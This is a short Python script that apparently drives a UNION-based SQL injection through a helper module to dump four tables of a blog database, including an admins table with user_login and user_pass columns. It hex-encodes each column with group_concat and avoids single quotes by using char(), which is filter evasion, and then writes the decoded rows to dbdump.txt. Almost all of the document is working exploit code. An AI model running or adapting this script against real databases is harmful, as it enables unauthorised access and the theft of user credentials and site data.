# -*- coding: utf-8 -*-
"""Full database dump of all 4 tables, hex-decoded, to a file. No single quotes allowed."""
import sys, re
sys.path.insert(0, ".")
from sq import scalar, union  # noqa

TABLES = {
    "posts": ["id", "title", "slug", "content", "author", "tags", "created_at"],
    "comments": ["id", "post_id", "author", "body", "created_at"],
    "tags": ["id", "name"],
    "admins": ["id", "user_login", "user_pass"],
}

out = []
for tbl, cols in TABLES.items():
    for col in cols:
        expr = "(select group_concat(hex(coalesce(%s,char(45))),char(124)) from %s)" % (col, tbl)
        st, rows = union(expr)
        if st == "ERR":
            out.append("%s.%s ERR %s" % (tbl, col, rows))
            continue
        hx = rows[0][0] if rows else ""
        if not hx or hx.startswith("<"):
            out.append("%s.%s EMPTY/NONE %s" % (tbl, col, hx))
            continue
        try:
            # group_concat with | separator, each value is hex
            parts = [bytes.fromhex(p).decode("utf-8", "replace") for p in hx.split("|")]
            out.append("%s.%s = %r" % (tbl, col, parts))
        except Exception as e:
            out.append("%s.%s RAW %s (%s)" % (tbl, col, hx[:400], e))

txt = "\n\n".join(out)
open("dbdump.txt", "w", encoding="utf-8").write(txt)
print(txt[:6000])
print("\n[total chars]", len(txt))
